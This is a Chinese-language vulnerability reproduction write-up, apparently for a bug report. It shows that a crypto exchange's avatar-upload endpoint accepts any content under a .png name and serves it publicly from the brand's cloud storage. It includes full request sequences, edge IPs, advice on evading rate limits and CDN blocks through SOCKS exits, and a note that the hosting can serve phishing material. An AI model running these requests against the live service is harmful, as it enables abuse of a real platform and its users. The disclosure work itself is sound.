# Aivora /spot/api/user/uploadAvatar：扩展名白名单 + 零内容校验 + public-read OBS 对象

## 结论一句话

`POST /spot/api/user/uploadAvatar` 只校验**文件名扩展名**（png/jpg 放行），**完全不校验内容**，并把对象写入华为云 OBS `aivora-public` 桶的 **public-read 前缀** `user/avatar/<uid>/<ts>.<ext>`。任一自注册账号即可在品牌 OBS 域公开托管任意字节。

- 成立：品牌域匿名托管任意内容（HTML/JS/文本/二进制）
- 不成立（实测判死）：同域存储型 XSS、命令执行
- 配套缺陷：`/spot/api/user/modifyAvatarUrl` 对 `avatarUrl` 零校验，任意字符串原样写入用户资料

## 前置条件

1. 任一自注册账号的 `exchange-token`（64hex，普通用户即可，无需管理员）。
2. 一条能落到源站应用层的出口：
   ```
   curl.exe -x socks4a://<SOCKS_EXIT>:4145 \
            --resolve ws.aivora.com:443:<EDGE_IP> ...
   ```
   边缘 IP 例：104.166.162.40 / .42 / .44 / .183 / .185 / .187。本机有 TUN/fake-IP/全局代理时，必须显式 `-x` 并 `--resolve`（socks4a 在代理侧解析域名），否则拿到本地代理拦截页会误判。
3. 请求头组合（缺一会 404 或命中旧路由）：
   ```
   Host: ws.aivora.com
   X-Forwarded-Host: api.aivora.com
   platform: ANDROID
   exchange-client: app
   x-app-version: 5.6.5
   exchange-language: en_us
   exchange-token: <REDACTED>
   ```
4. 串行、间隔 ≥4.9s，否则边缘 429。

## 请求 1：合法基线（正控，必须先跑）

```http
POST /spot/api/user/uploadAvatar HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
exchange-token: <REDACTED>
Content-Type: multipart/form-data; boundary=----zzq68360

------zzq68360
Content-Disposition: form-data; name="file"; filename="a.png"
Content-Type: image/png

<67B 1x1 PNG>
------zzq68360--
```

响应：
```http
HTTP 200 / 169B
{"code":"0","msg":"Succeed","data":"https://aivora-public.obs.ap-southeast-3.myhuaweicloud.com/user/avatar/<uid>/20261110112106678000.png","succ":true}
```

curl 等价：
```bash
curl -sS -k --noproxy '*' -x socks4a://<SOCKS_EXIT>:4145 \
  --resolve ws.aivora.com:443:<EDGE_IP> \
  -H 'Host: ws.aivora.com' -H 'X-Forwarded-Host: api.aivora.com' \
  -H 'platform: ANDROID' -H 'exchange-client: app' -H 'x-app-version: 5.6.5' \
  -H 'exchange-language: en_us' -H 'exchange-token: <REDACTED>' \
  -F 'file=@x.png;type=image/png;filename=a.png' \
  'https://ws.aivora.com/spot/api/user/uploadAvatar'
```

## 请求 2：内容零校验（正文换成 HTML+script，文件名仍 .png）

```http
POST /spot/api/user/uploadAvatar HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
exchange-token: <REDACTED>
Content-Type: multipart/form-data; boundary=----zzq68360

------zzq68360
Content-Disposition: form-data; name="file"; filename="d1.png"
Content-Type: image/png

<html><body><h1>zzq68360</h1><script>document.title="XSS68360"</script></body></html>
------zzq68360--
```

响应：
```http
HTTP 200 / 169B
{"code":"0","msg":"Succeed","data":"https://aivora-public.obs.ap-southeast-3.myhuaweicloud.com/user/avatar/<uid>/20261110112212175055.png","succ":true}
```

> 正文不是合法图片也照收 —— 服务端根本没解码内容。

## 请求 3：匿名回读（判 public-read）

```bash
curl -sS -k --noproxy '*' -D - \
  'https://aivora-public.obs.ap-southeast-3.myhuaweicloud.com/user/avatar/<uid>/20261110112212175055.png'
```

```http
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: 85
Content-Disposition: attachment

<html><body><h1>zzq68360</h1><script>document.title="XSS68360"</script></body></html>
```

判据：200 + 字节与提交完全一致 + 无任何凭据参与。

## 请求 4：扩展名是唯一的门（对照测绘）

同端点、同正文（合法 1x1 PNG）、part CT 均为 `image/png`，只改 filename：

| filename | 结果 |
|---|---|
| `x.jpg` | 200 / 169B `code=0`（放行） |
| `x.png` | 200 / 169B `code=0`（放行） |
| `x.html` | 200 / 118B `{"code":"10001","msg":"An abnormal system, please contact the administrator.","data":null,"succ":false}` |
| `x.svg` | 同上 10001 |
| `x.jsp` | 同上 10001 |
| `x`（无扩展名） | 同上 10001 |

⇒ 白名单只认扩展名，内容不被解码，因此不存在"改 CT 绕过"的必要——直接把恶意内容塞进 .png 即可。

## 边界：为什么不是存储型 XSS（实测判死，报告里不要升级）

对象响应由服务端固定：

```
Content-Type: image/png
Content-Disposition: attachment
```

浏览器不会把 `attachment` + `image/png` 的对象当作页面渲染，`<script>` 不执行。要升级成同域存储型 XSS 必须同时满足：文件名 `.html` 能过 **或** 响应 CT 为 `text/html` 且无 `Content-Disposition` —— 实测两项均否。

同时也未取得命令执行/反序列化。

## 配套缺陷：modifyAvatarUrl 零校验

```http
POST /spot/api/user/modifyAvatarUrl HTTP/1.1
Host: ws.aivora.com
exchange-token: <REDACTED>
Content-Type: application/json

{"avatarUrl":"common/image/<私有key>.html"}
```

```http
HTTP 200 / 67B
{"code":"0","msg":"Succeed","data":null,"succ":true}
```

随后 `POST /spot/api/common/user_info` → 200 / 5855B，`data.avatarUrl` 原样回显该字符串。

意义：`avatarUrl` 可指向任意 URL 或任意桶内 key（含私有 `common/*` 前缀对象），即把任意上传对象挂成头像字段；若前端对 avatarUrl 有其它信任用法（拼接、二次渲染），存在进一步利用面。

## 私有前缀对照（证明不是整桶全公开，报告要写清范围）

- `upload_img` 产物落在 `common/*`，私有：
  ```
  GET https://obs.aivora.com/common/image/<key>.html  → 403 Forbidden / 263B（Server: openresty / CloudServiceDiscount: CDN）
  ```
- CDN 正控（证明 CDN 回源本身是通的，403 不是路径写错）：
  ```
  GET https://obs.aivora.com/operate-web/backstage/en_US.json → 200 / application/json / 195010B
  ```

⇒ 只有 `user/avatar/<uid>/` 是 public-read；不要写成"整桶可读"。

## 失败时的常见原因

1. **429 / 89B（Server: CW）或 403 + `X-CCDN-FORBID-CODE: 020100`**：边缘拒绝。换 SOCKS 出口、`--resolve` 钉边缘 IP、关闭本机 TUN（`--noproxy '*'`）。
2. **返回 10001**：不是"有内容校验"，而是扩展名不在白名单。把 filename 改回 `.png` 复测。
3. **合法 PNG 也 10001**：先确认 multipart 字段名是 `file`（不是 `avatar`/`image`），且 part 带 `Content-Type: image/png`。
4. **匿名 GET 403/404**：public-read 不成立（可能桶策略改了），此时只能报"上传成功"，不能报"公开可读"。
5. **404 / 空体**：缺 `X-Forwarded-Host: api.aivora.com` 或版本头不对；先用请求 1 正控确认路由。

## 影响面（务实表述）

- 品牌域 `aivora-public.obs.ap-southeast-3.myhuaweicloud.com`（及 CDN `obs.aivora.com`）匿名托管任意字节：可用于投放钓鱼页素材、伪造官方下载、绕过内容审核与邮件/IM 白名单。
- 对象路径可预测（`user/avatar/<uid>/<ts>.png`），配合 `modifyAvatarUrl` 把任意对象挂到用户资料，形成"官方域头像外链"。
- 不构成同域 XSS、不构成 RCE；严重度 medium。